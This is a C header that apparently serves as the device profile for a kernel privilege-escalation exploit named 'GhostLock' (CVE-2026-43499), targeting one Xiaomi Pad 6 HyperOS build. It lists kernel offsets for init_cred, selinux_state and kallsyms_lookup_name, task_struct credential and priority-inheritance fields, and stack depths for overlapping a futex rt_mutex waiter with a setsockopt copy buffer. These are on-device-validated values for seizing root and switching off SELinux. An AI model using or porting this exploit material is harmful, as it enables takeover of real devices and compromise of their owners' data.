/*
 * target_pipa.h - GhostLock (CVE-2026-43499) target profile for
 * Xiaomi Pad 6 (pipa, 23043RP34G / 23043RP34C, SM8250-AC / Snapdragon 870)
 * HyperOS OS2.0.6.0.UMZRUXM (RU) / Android 14 / kernel 4.19.157-perf-g11e56ad66dc9
 *
 * Derived from the REAL RU kernel Image extracted from the official OTA
 *   pipa_ru_global-ota_full-OS2.0.6.0.UMZRUXM-user-14.0-2bec2bf7f6.zip
 *   (payload.bin partition "boot", sha256 996f82c6ec0216efb4802713b905a525cde9e9eb09100ac031361da080a23ce7)
 * whose banner matches the device exactly:
 *   Linux version 4.19.157-perf-g11e56ad66dc9 (builder@pangu-...) #1 SMP
 *   PREEMPT Sat Aug 9 10:21:01 UTC 2025
 *
 * NOTE: the global UMZMIXM image has the same base offsets for most symbols,
 * but its code layout in sock.c/socket.c is shifted by -0x1000 relative to
 * this RU build (e.g. __schedule / do_ip_setsockopt).  All offsets below were
 * re-verified against pipa_ru_vmlinux.elf (vmlinux-to-elf, 137161 symbols,
 * base 0xffffff8008080000); the fused futex/entry/data offsets are identical.
 *
 * Source image: pipa_ru_kernel.Image (52,826,128 bytes)
 *   -> vmlinux-to-elf -> pipa_ru_vmlinux.elf / pipa_ru_vmlinux.nm
 * Symbol offsets below are (nm address - 0xffffff8008080000).
 *
 * DO NOT reuse these numbers on another build.
 */

/* ---- image offsets (symbol address minus _text) ---- */
#define OFF_INIT_TASK             0x2f9c140ULL  /* init_task (same in GL/RU) */
#define OFF_INIT_CRED             0x2fabea8ULL  /* init_cred (same in GL/RU) */
#define OFF_PERF_PARANOID         0x2f8e234ULL  /* sysctl_perf_event_paranoid */
#define OFF_SELINUX_STATE         0x3d3b000ULL  /* selinux_state (enforcing @ +0) */
#define OFF_RND_VA_SPACE          0x2f8e348ULL  /* randomize_va_space */
#define OFF_INIT_STACK            0x2f80000ULL  /* init_thread_union, 16 KiB stack */
#define OFF_SCHED_SETSCHED        0x82d58ULL    /* __arm64_sys_sched_setscheduler */
#define OFF_KALLSYMS_LOOKUP_NAME  0x121880ULL   /* kallsyms_lookup_name */
#define OFF_SCHEDULE              0x1518018ULL  /* __schedule (RU; GL was 0x1517018) */

/* ---- struct offsets, verified by disassembly of the RU image ---- */
/* __arm64_sys_getuid @ 0xffffff80080dbc30:
 *   mrs x8, SP_EL0              @ +0x00
 *   ldr x8, [x8, #0x7e8]        @ +0x08  ; task->cred
 *   ldr w8, [x8, #0x4]          @ +0x10  ; cred->uid
 * __arm64_sys_geteuid @ 0xffffff80080dbc50 confirms same 0x7e8 / euid @ +0x14. */
#define TASK_CRED        0x7e8
/* rt_mutex_adjust_prio_chain @ 0xffffff800814ec98 /
 * task_blocks_on_rt_mutex @ 0xffffff800814f938:
 *   ldr w8,  [x20, #0xac]       ; task->prio
 *   str w8,  [x21, #0x40]       ; waiter->prio
 *   add x24, x2,  #0x8b4        ; task->pi_lock
 *   ldr x8,  [x19, #0x8c0]      ; task->pi_waiters (rb_root.rb_node)
 *   ldr x25, [x19, #0x8d8]      ; task->pi_blocked_on
 *   ldr x8,  [x25, #0x38]       ; waiter->lock */
#define TASK_PRIO        0xac
#define TASK_PI_WAITERS  0x8c0
#define TASK_PI_LOCK     0x8b4
#define TASK_PI_BLOCKED  0x8d8

/* ---- stack geometry (RU image disassembly) ---- */
/* Entry overhead at syscall-function entry = 0x190 (pt_regs + el0_svc_handler
 * stp 0x10 + el0_svc_common stp 0x40).  Validated on device: futex_lock_pi
 * @0x114f20 (sub sp,#0x190 ; x29=sp+0x130) measured sp_depth=0x5b0,
 * fp_depth=0x480 = 0x190+0x70+0x60+0x1c0+0x190 and x29=sp+0x130.
 *   __arm64_sys_futex  @0x1156e0: sub sp,#0x70 ; x29=sp+0x20
 *   do_futex           @0x111d38: stp [sp,#-0x60]! ; sub sp,#0x1c0
 *       waiter = x29 - 0xc8  (sub x0, x29, #0xc8 @ 0xffffff8008192e50)
 *       -> depth 0x190 + 0xd0 + 0xc8 = 0x328
 *   futex_lock_pi      @0x114f20: sub sp,#0x190 ; x29=sp+0x130
 *
 * do_ip_setsockopt @0x12e4bf8: sub sp,#0x190 ; x29=sp+0x130
 *   copy 0x108 bytes to sp+0x20 (mov w2,#0x108 / add x0,sp,#0x20 @
 *   0xffffff8009364ec0)
 *   call chain frames: __arm64_sys_setsockopt -0x50 (0x928d908),
 *   sock_common_setsockopt -0x10 (0x9298fa0), udp_setsockopt -0x10
 *   (0x9397f98), ip_setsockopt -0x30 (0x9364b68), do_ip_setsockopt -0x190
 *   -> sp depth 0x190+0x50+0x10+0x10+0x30+0x190 = 0x3c0; x29 depth 0x290;
 *      copy dest sp+0x20 depth 0x3a0, covering depths [0x298, 0x3a0].
 *   The waiter (depth 0x328) lies inside it at buffer offset 0x3a0-0x328=0x78.
 * Absolute depths are validated on-device with stackprobe (perf, read-only). */
#define WAITER_DEPTH 0x328
#define STAMP_DEPTH  0x3a0
#define STAMP_OFF(f) (STAMP_DEPTH - WAITER_DEPTH + (f))
